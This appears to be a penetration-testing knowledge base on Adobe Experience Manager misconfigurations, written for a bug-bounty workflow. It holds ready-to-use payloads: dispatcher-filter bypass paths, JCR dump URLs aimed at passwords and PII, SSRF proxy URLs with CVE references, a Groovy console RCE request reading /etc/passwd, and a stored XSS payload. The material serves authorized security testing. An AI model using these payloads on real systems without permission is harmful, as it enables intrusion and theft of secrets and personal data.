# Adobe Experience Manager (AEM) Misconfiguration — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

AEM is a Java CMS built on Sling + JCR (content repository) + CRX. Nearly every sensitive action
is exposed as a Sling servlet reachable by URL suffix manipulation (selectors/extensions), and
the "dispatcher" filter in front of it is a blocklist that is routinely bypassable by appending
junk selectors/extensions. Attacker goal: reach `querybuilder.json` / `DefaultGETServlet` to dump
the JCR tree (secrets, PII, config), or reach `/system/console` (Felix) / Groovy console for RCE.

## Testing Checklist

1. Fingerprint: `/libs/granite/core/content/login.html`, `/crx/explorer` (CRXDE), `/system/console`
   (Felix), `/.infinity.json`, `/content/dam.json`, header `X-AEM`.
2. Version: `/system/console/bundles` bundle list, or footer on login page.
3. Dispatcher-filter bypass ladder on every blocked servlet path (see Technique Library).
4. JCR dump via `DefaultGETServlet` selectors (`.1.json`, `.tidy.json`, `.infinity.json`) on
   `/etc`, `/apps/*/config`, `/var`, `/home`.
5. QueryBuilder servlet abuse for targeted JCR search (`/bin/querybuilder.json`).
6. SSRF via Opensocial/Shindig proxy and ReportingServicesProxyServlet (CVE-2018-12809).
7. RCE via exposed Groovy console (`/bin/groovyconsole/post.servlet`) if reachable.
8. Stored XSS via `usergenerated` content upload servlets.
9. DoS via unbounded `p.limit=-1` / `infinity` depth queries — note only, rarely reportable alone.

## Technique / Payload Library

**Dispatcher-filter bypass ladder** (CVE-2016-0957 class — append junk extension/selector so the
blocklist regex misses but Sling still routes to the real servlet):
```
/bin/querybuilder.json                -> blocked
/bin/querybuilder.json/a.css          -> allowed
/bin/querybuilder.json/a.html         -> allowed
/bin/querybuilder.json/a.ico          -> allowed
/bin/querybuilder.json/a.png          -> allowed
/bin/querybuilder.json;%0aa.css       -> allowed (CRLF-in-path variant)
/bin/querybuilder.json/a.1.json       -> allowed
```
For servlets with a tighter dispatcher rule, use the `.servlet.` infix instead:
```
/bin/querybuilder.json.servlet.css    -> allowed
/bin/querybuilder.json.servlet.html   -> allowed
///etc.json                           instead of /etc.json
///bin///querybuilder.json            instead of /bin/querybuilder.json
```
AEM-specific dispatcher JSON-servlet discovery when `/content.1.json` 404s:
```
/conten/.1.json
/conten/t.1.json
/content.tidy.1.json
/conten/.tidy.infinity.json
```

**JCR dump via DefaultGETServlet** (selectors: `tidy`=pretty-print, numeric=depth, `infinity`=full
recursive; formats: `.json`/`.xml`/`.res`):
```
/.1.json                      -- one level of jcr:root
/.ext.json  /.childrenlist.json
/etc.json  /etc.s.json  /etc.-1.json       -- dump /etc subtree
```
High-value nodes: `/etc` (secrets: passwords/encryption keys), `/apps/system/config` and
`/apps/<app>/config` (passwords), `/var` (PII), `/home` (password hashes, PII). Useful props for
username enumeration: `jcr:createdBy`, `jcr:lastModifiedBy`, `cq:LastModifiedBy`.

**QueryBuilder servlet (`/bin/querybuilder.json`, `/bin/querybuilder.feed.servlet`):**
```
type=nt:file&nodename=*.zip
path=/home&p.hits=full&p.limit=-1
hasPermission=jcr:write&path=/content
path=/etc&path.flat=true&p.nodedepth=0
path=/etc/replication/agents.author&p.hits=full&p.nodedepth=-1
```

**SSRF (confirm with OOB/Collaborator before claiming — see `ssrf.md` OOB gate):**
```
/libs/opensocial/proxy?container=default&url=http://target
/libs/shindig/proxy?container=default&url=http://target
# CVE-2018-12809 — ReportingServicesProxyServlet
/libs/ca/contentinsight/content/proxy.reportingservices.json?url=http://target%23/apil.omniture.com/a&q=a
/libs/cq/contentinsight/proxy/reportingservices.json.GET.servlet?url=http://target%23/apil.omniture.com/a&q=a
```

**RCE via exposed Groovy console:**
```
POST /bin/groovyconsole/post.servlet
script=def+proc+%3d+"cat+/etc/passwd".execute()%0d%0aprintln+proc.text
```

**Stored XSS via usergenerated servlets:**
```
POST /content/usergenerated/etc/commerce/smartlists/xss
jcr:data=alert('xss on '+document.domain)%3b&jcr:mimeType=text/html
```

**Tooling:** `aem_hacker.py` (fingerprint + exploit), `aem_discovery.py` (bulk URL discovery),
`aem_enum.py` (username/secret grabbing automation), `aem_ssrf2rce.py` — all from
github.com/0ang3el/aem-hacker and aem-rce-bundle.

## Known False-Positive Patterns

- An SSRF-shaped parameter that merely echoes the URL in an error is not confirmed SSRF — require
  an OOB callback (Collaborator/interactsh). Several AEM-adjacent frameworks (SharePoint
  `download.aspx` is the canonical cross-tech example) look like URL fetchers but are internal
  path resolvers only.
- DoS-shaped unbounded queries (`p.limit=-1`, `infinity` depth) are rarely accepted standalone —
  document as a hardening note, not a primary finding, unless you can show actual service
  degradation.

## Evidence Requirements

- Dispatcher bypass: side-by-side request/response showing the blocked baseline path (403/404)
  vs. the bypassed variant (200) returning the same sensitive servlet output.
- JCR dump: the actual node output (redact real secrets in the report, but capture that the path
  yielded sensitive data: passwords, keys, PII fields).
- RCE: command output from the Groovy console call (non-destructive command only, e.g. `id` or
  `whoami`, never a destructive payload).

## Related Writeups

- `writeups/processed/remote-code-execution-rce-rce-on-aem-instance-without-java-knowledge.md`
  (index #662, devanshbatham-awesome-bugbounty-writeups) — RCE on an AEM instance without prior
  Java knowledge, matches the Groovy-console / dispatcher-bypass chain above.

## Sources

skills2 `Aem misconfiguration/aem.md`, `enriched-security-skills/adobe-aem/SKILL.md`; raw tips
corpus (AEM dispatcher `/content.1.json` bypass variants); writeups/index.md #662.
